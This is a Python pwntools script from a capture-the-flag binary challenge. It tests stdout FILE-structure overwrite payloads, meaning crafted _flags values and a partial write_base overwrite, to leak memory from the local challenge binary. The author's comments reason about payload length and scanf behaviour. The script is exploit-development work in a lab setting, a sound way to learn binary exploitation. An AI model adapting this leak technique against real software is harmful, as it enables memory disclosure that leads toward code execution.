import sys
from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

def test_leak_payload(payload):
    p = process([loader, '--library-path', libc_dir, elf.path])
    p.recvuntil(b": ")
    p.sendline(payload)
    try:
        res = p.recv(timeout=2)
    except Exception as e:
        res = b"ERROR: " + str(e).encode()
    p.close()
    return res

# Test flag variations with 40-byte payloads
# Layout:
# 0x00 (4): flags
# 0x04 (4): 0
# 0x08 (8): read_ptr (0)
# 0x10 (8): read_end (0)
# 0x18 (8): read_base (0)
# 0x20 (8): write_base

test_flags = [
    0xfbad1800,
    0xfbad2887,
    0xfbad1887,
    0xfbad2008,
    0xfbad8000,
]

for fl in test_flags:
    # Try different write_base low bytes (e.g. 1 byte overwrite or partial)
    # If payload is 33 bytes, 34 bytes, 40 bytes:
    p33 = p32(fl) + p32(0) + p64(0)*3 + b"\x80"
    p33_pad = p33.ljust(40, b"\x00") # ljust with null bytes or whatever
    # wait, if we send p33_pad (40 bytes), write_base has \x80 followed by \x00s, so write_base = 0x80 (invalid address)
    # What if write_base is 1 byte overwrite of the existing write_base?
    # Wait, scanf replaces the memory, so all 40 bytes are written!
    # If write_base is written, we must supply 8 bytes for write_base (or send fewer than 40 bytes, say 33 bytes!)
    print(f"Testing flag {hex(fl)} with 33 bytes payload...")
    res = test_leak_payload(p33)
    print(f"Flag {hex(fl)} res len {len(res)}: {repr(res[:64])}")
